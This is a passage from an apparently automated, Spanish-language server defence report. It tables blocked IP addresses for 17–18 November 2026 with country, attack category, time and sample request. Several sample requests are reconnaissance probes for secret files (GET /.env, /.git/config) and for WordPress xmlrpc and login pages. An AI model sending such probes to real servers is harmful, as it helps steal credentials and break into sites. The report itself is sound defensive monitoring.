| 77 | China (Guancheng) | `39.149.191.77` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 19:01:09` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 78 | United States (Santa Clara) | `147.185.132.198` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 19:00:43` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 79 | France (Roubaix) | `91.196.152.176` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 18:57:13` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 80 | France (Roubaix) | `91.196.152.177` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 18:57:10` | 1 | `\x16\x03\x03\x02a\x01\x00\x02]\x03\x03\xA6\x9...` | Bloqueado (`DROP` + `444`) |
| 81 | United States (Des Moines) | `20.118.204.38` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 18:10:42` | 1 | `GET /actuator/health HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 82 | United States (Santa Clara) | `43.130.39.254` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 18:04:18` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 83 | United States (Des Moines) | `20.40.218.159` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 18:01:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 84 | United States (Santa Clara) | `43.153.48.240` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 17:59:00` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 85 | Belgium (Brussels) | `34.38.39.181` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 17:48:51` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 86 | Belgium (Brussels) | `35.195.40.172` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 16:43:03` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 87 | China (Chaowai) | `103.203.56.2` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 16:14:19` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 88 | Brazil (Rio Negrinho) | `187.17.228.241` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 14:54:56` | 1 | `GET /admin/config.php HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 89 | France (Massy) | `216.180.246.100` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 14:48:27` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 90 | France (Paris) | `77.239.124.252` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 14:37:56` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 91 | The Netherlands (Amsterdam) | `134.122.60.26` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 14:25:38` | 1 | `SSTP_DUPLEX_POST /sra_{BA195980-CD49-458b-9E2...` | Bloqueado (`DROP` + `444`) |
| 92 | Argentina (Tortuguitas) | `190.6.255.27` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 14:15:15` | 1 | `GET /wp-admin/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 93 | Argentina (Recreo) | `38.10.113.165` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 14:15:14` | 1 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 94 | Bangladesh (Mātuail) | `103.214.217.25` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 14:01:27` | 1 | `GET /wp-admin/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 95 | Mexico (Mexico City) | `148.222.132.44` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 14:01:25` | 1 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 96 | United States (Boydton) | `20.55.19.38` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 13:32:27` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 97 | Bangladesh (Muktāgācha) | `103.148.115.46` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 13:14:37` | 1 | `POST /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 98 | Bangladesh (Tangail) | `202.37.47.48` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 13:14:29` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 99 | France (Gravelines) | `91.231.89.2` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 13:03:02` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 100 | United States (Ashburn) | `43.130.116.87` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 12:57:29` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 101 | South Korea (Seoul) | `43.155.188.157` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 12:54:16` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 102 | Argentina (Río Tercero) | `201.231.231.151` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:18:01` | 1 | `POST /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 103 | Russia (Pushkino) | `178.212.250.74` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:18:00` | 1 | `GET /wp-admin/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 104 | United States (Chula Vista) | `68.101.216.80` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:17:54` | 1 | `POST /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 105 | Indonesia (Ploso) | `103.88.170.227` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:17:54` | 1 | `GET /wp-admin/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 106 | Brazil (Palhoça) | `45.166.205.172` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:17:47` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 107 | Bangladesh (Bherāmāra) | `103.181.162.96` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:17:46` | 1 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 108 | Palestine (Hebron) | `82.205.66.16` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:17:40` | 1 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 109 | South Africa (Johannesburg) | `197.185.184.48` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:17:40` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 110 | Uzbekistan (Tashkent) | `213.230.78.204` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:15:34` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 111 | Russia (Perm) | `37.79.174.223` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:15:32` | 1 | `POST /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 112 | Indonesia (Bogor) | `103.83.93.255` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:15:31` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 113 | Mexico (Jacona de Plancarte) | `189.135.152.193` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:15:31` | 1 | `POST /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 114 | United States (Des Moines) | `20.118.235.80` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 11:54:53` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 115 | United States (Waltham) | `154.12.2.130` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 11:53:44` | 1 | `GET /redfish/v1/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 116 | Brazil (Palmital) | `186.219.234.148` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 11:50:41` | 1 | `POST /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 117 | India (Jaipur) | `106.205.153.227` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 11:50:36` | 1 | `GET /wp-admin/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 118 | Nepal (Itahari) | `103.191.131.237` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 11:50:28` | 1 | `GET /wp-admin/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 119 | Russia (St Petersburg) | `104.28.196.110` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 11:50:17` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 120 | Bangladesh (Chittagong) | `103.135.252.132` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 11:50:16` | 1 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 121 | Russia (Nizhnevartovsk) | `178.72.99.85` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 11:50:09` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 122 | Algeria (Sétif) | `105.108.75.158` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 11:50:08` | 1 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 123 | United States (San Antonio) | `40.124.80.46` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 11:49:37` | 1 | `GET /owa/auth/x.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 124 | United States (Pleasanton) | `199.165.159.69` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 11:43:54` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 125 | United States (Pleasanton) | `199.165.159.65` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 11:40:04` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 126 | Indonesia (Jember) | `103.224.65.70` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 11:33:17` | 1 | `GET /wp-admin/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 127 | Oman (Muscat) | `37.41.212.223` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 11:33:11` | 1 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 128 | Germany (Frankfurt am Main) | `194.88.98.117` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 11:26:18` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 129 | Germany (Frankfurt am Main) | `69.5.169.183` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 11:26:18` | 1 | `\x00\x0E8,\x08\xC8\xAF,7\x80\x0F\x00\x00\x00\...` | Bloqueado (`DROP` + `444`) |
| 130 | Germany (Frankfurt am Main) | `69.5.169.133` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 11:26:18` | 1 | `\x16\x03\x01\x02\x9F\x01\x00\x02\x9B\x03\x03x...` | Bloqueado (`DROP` + `444`) |
| 131 | Germany (Frankfurt am Main) | `69.5.169.170` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 11:26:18` | 1 | `\x16\x03\x01\x02\x90\x01\x00\x02\x8C\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 132 | Germany (Frankfurt am Main) | `69.5.169.181` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 11:26:18` | 1 | `\x16\x03\x01\x02\xA2\x01\x00\x02\x9E\x03\x03Q...` | Bloqueado (`DROP` + `444`) |
| 133 | Germany (Frankfurt am Main) | `69.5.169.234` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 11:26:18` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 134 | The Netherlands (Amsterdam) | `193.176.31.226` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 11:26:09` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 135 | Philippines (Makati City) | `119.92.52.91` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 10:33:16` | 1 | `POST /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 136 | Pakistan (Lahore) | `39.37.170.229` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 10:33:15` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 137 | United States (Cedar Knolls) | `66.175.213.4` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 09:48:46` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 138 | United States (Santa Clara) | `205.169.39.41` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 09:34:50` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 139 | India (Kota) | `157.48.82.46` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:26:56` | 1 | `GET /wp-admin/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 140 | Malaysia (Seberang Jaya) | `180.75.242.0` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:26:50` | 1 | `POST /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 141 | Russia (Bishtyubinka) | `5.43.131.177` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:26:49` | 1 | `GET /wp-admin/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 142 | Ukraine (Dnipro) | `195.96.143.50` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:26:43` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 143 | United States (Homer Glen) | `73.111.38.11` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:26:43` | 1 | `POST /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 144 | India (Proddatūr) | `103.178.156.18` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:26:37` | 1 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 145 | Iraq (Baghdad) | `37.238.213.19` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:26:34` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 146 | Ukraine (Odesa) | `195.62.36.78` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:26:30` | 1 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 147 | Indonesia (Bekasi) | `118.137.223.102` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:02:07` | 1 | `POST /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 148 | Burkina Faso (Ouagadougou) | `102.179.207.235` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:02:03` | 1 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 149 | China (Guangzhou) | `183.204.62.122` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 08:52:34` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 150 | United States (Atlanta) | `45.79.207.110` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 08:49:30` | 1 | `\x16\x03\x01\x00u\x01\x00\x00q\x03\x03\xD2` | Bloqueado (`DROP` + `444`) |
| 151 | United States (San Antonio) | `20.65.219.156` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 08:40:31` | 1 | `GET /ReportServer HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 152 | Singapore (Singapore) | `43.159.36.180` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 07:57:03` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 153 | United States (Santa Clara) | `43.153.54.138` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 07:53:17` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 154 | Belgium (Brussels) | `34.77.125.222` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 07:47:25` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 155 | United States (Pleasanton) | `65.49.1.24` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 07:38:14` | 1 | `\x16\x03\x01\x00{\x01\x00\x00w\x03\x03\x14J*J...` | Bloqueado (`DROP` + `444`) |
| 156 | United States (Atlanta) | `172.105.157.139` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 07:37:08` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 157 | United States (Minkler) | `47.88.94.28` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 07:27:27` | 1 | `GET /static/admin/javascript/hetong.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 158 | United States (Minkler) | `47.88.101.3` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 07:27:26` | 1 | `GET /Public/home/js/check.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 159 | United States (Santa Clara) | `47.251.11.3` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 07:27:24` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 160 | Belgium (Brussels) | `34.53.201.24` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 07:27:15` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 161 | United Kingdom (Slough) | `178.62.39.132` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 07:21:00` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 162 | United States (Cedar Knolls) | `173.255.225.25` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 07:10:58` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 163 | United States (North Bergen) | `198.199.86.152` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 05:45:18` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 164 | The Netherlands (Amsterdam) | `91.92.40.236` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 05:38:22` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 165 | Belgium (Brussels) | `35.210.108.150` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 05:30:58` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 166 | United States (Des Moines) | `20.84.147.59` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 03:58:39` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 167 | United States (Pleasanton) | `199.165.159.153` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 03:33:24` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 168 | France (Gravelines) | `85.217.140.48` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 02:58:37` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 169 | United States (Ashburn) | `43.165.65.117` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 02:36:33` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 170 | Germany (Frankfurt am Main) | `49.51.141.76` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 02:33:34` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 171 | United States (North Bergen) | `159.223.98.198` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 02:32:20` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 172 | The Netherlands (Amsterdam) | `89.248.173.161` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 02:25:17` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 173 | United States (Boydton) | `20.124.80.76` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 02:07:00` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 174 | Poland (Warsaw) | `172.69.155.7` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-18 01:51:07` | 1 | `GET /.git/HEAD HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 175 | Poland (Warsaw) | `172.69.155.6` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-18 01:51:07` | 1 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 176 | Belgium (Brussels) | `34.156.156.224` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 01:47:50` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 177 | The Netherlands (Amsterdam) | `89.248.173.160` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 01:34:01` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 178 | Germany (Frankfurt am Main) | `164.92.132.165` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 01:12:20` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 179 | United States (Santa Clara) | `205.210.31.242` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 00:22:32` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-17 (208 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | Switzerland (Rümlang) | `179.43.171.130` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 13:33:52` | 126 | `GET /.env HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 2 | Germany (Aachen) | `213.209.159.133` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 21:51:12` | 79 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 3 | Qatar (Doha) | `34.18.205.205` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 08:09:25` | 45 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 4 | The Netherlands (Amsterdam) | `45.148.10.62` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 10:28:58` | 42 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 5 | United States (Los Angeles) | `154.51.242.149` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-17 02:51:54` | 41 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 6 | The Netherlands (Amsterdam) | `93.174.93.12` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 06:58:07` | 39 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 7 | The Netherlands (Utrecht) | `89.248.172.33` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 06:58:25` | 33 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 8 | Poland (Warsaw) | `89.248.171.24` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 06:58:25` | 27 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 9 | Hong Kong (Sheung Wan) | `45.138.12.6` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 05:50:27` | 21 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 10 | France (Paris) | `51.159.125.200` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 06:26:27` | 20 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 11 | United States (Ashburn) | `5.161.78.108` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 13:43:51` | 12 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 12 | United States (Los Angeles) | `165.154.162.193` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-17 08:01:47` | 11 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 13 | The Netherlands (Amsterdam) | `80.82.77.202` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 06:58:25` | 10 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 14 | The Netherlands (Amsterdam) | `91.92.40.12` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 00:32:46` | 10 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 15 | Sweden (Stockholm) | `45.198.224.125` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 00:26:30` | 9 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 16 | Germany (Langen) | `45.135.193.198` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 04:50:44` | 8 | `\x16\x03\x01\x00\xEA\x01\x00\x00\xE6\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 17 | The Netherlands (Amsterdam) | `185.242.226.107` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:24:04` | 7 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 18 | United Kingdom (London) | `2.25.9.128` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:22:32` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 19 | Germany (Frankfurt am Main) | `167.94.146.62` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 22:19:01` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 20 | United States (Washington) | `34.145.195.5` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-17 22:01:08` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 21 | Spain (Zaragoza) | `18.100.84.61` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 20:42:51` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 22 | Chile (Santiago) | `34.176.57.80` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 20:42:39` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 23 | United States (Ashburn) | `34.201.38.121` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 20:42:36` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 24 | Germany (Frankfurt) | `3.123.32.59` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 20:42:11` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 25 | United States (Ann Arbor) | `66.132.186.182` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 16:02:50` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 26 | The Netherlands (Amsterdam) | `91.226.227.109` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-17 14:43:47` | 6 | `CONNECT cloudflare.com:443 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 27 | United States (Ann Arbor) | `66.132.172.101` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 04:50:52` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
